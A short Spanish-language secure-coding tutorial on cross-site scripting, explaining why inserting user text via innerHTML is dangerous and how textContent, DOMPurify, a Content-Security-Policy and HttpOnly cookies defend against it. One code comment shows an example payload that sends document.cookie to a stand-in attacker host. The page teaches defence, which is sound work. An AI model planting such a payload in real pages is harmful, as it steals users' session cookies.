---
title: "Cross-site scripting"
summary: 'El cross-site scripting (XSS) permite a un atacante ejecutar su código en los navegadores de otros usuarios a través de tu página. Escapa la salida y añade una CSP.'
---

## Texto no confiable, página confiable

```javascript
// XSS: attacker text runs as code in other users' browsers

// BAD: inserting user text as HTML
element.innerHTML = comment;
// comment = '<img src=x onerror="fetch(\'https://evil.test/?c=\' + document.cookie)">'
// -> the browser runs the attacker's code on your site

// GOOD: insert as text
element.textContent = comment;

// React / Vue / Angular escape by default. Danger zones:
//   dangerouslySetInnerHTML, v-html, [innerHTML], href="javascript:..."

// If you MUST show HTML (a rich-text editor), sanitize it first
import DOMPurify from 'dompurify';
element.innerHTML = DOMPurify.sanitize(userHtml);

// Extra layer: a Content-Security-Policy header
// Content-Security-Policy: default-src 'self'; script-src 'self'
```

```figure
type: flow
caption: "XSS almacenado."
items:
  - label: "El atacante publica un comentario"
    note: "Contiene código."
    icon: user
  - label: "Se guarda en la BD"
    note: "Sin limpiar."
    icon: database
  - label: "La víctima abre la página"
    note: "El comentario se inserta como HTML."
    icon: browser
  - label: "El código corre como la víctima"
    note: "Roba datos o actúa por ella."
    icon: warning
```

```figure
type: layers
caption: "Defensas."
items:
  - label: "Escapar la salida"
    note: "textContent, valores por defecto del framework."
    icon: check
  - label: "Sanear HTML"
    note: "DOMPurify cuando haga falta."
    icon: gear
  - label: "Cabecera CSP"
    note: "Limita qué scripts se ejecutan."
    icon: lock
  - label: "Cookies HttpOnly"
    note: "El código no puede leerlas."
    icon: lock
```

## Errores comunes

- Usar `innerHTML` o `v-html` con datos del usuario.
- Permitir enlaces `javascript:` desde la entrada del usuario.
- Creer que los filtros de entrada bastan. Escapa en la salida, según el contexto.

## Pruébalo tú mismo

Crea una página que muestre un comentario con `innerHTML`, prueba un payload inofensivo y luego cambia a `textContent`.
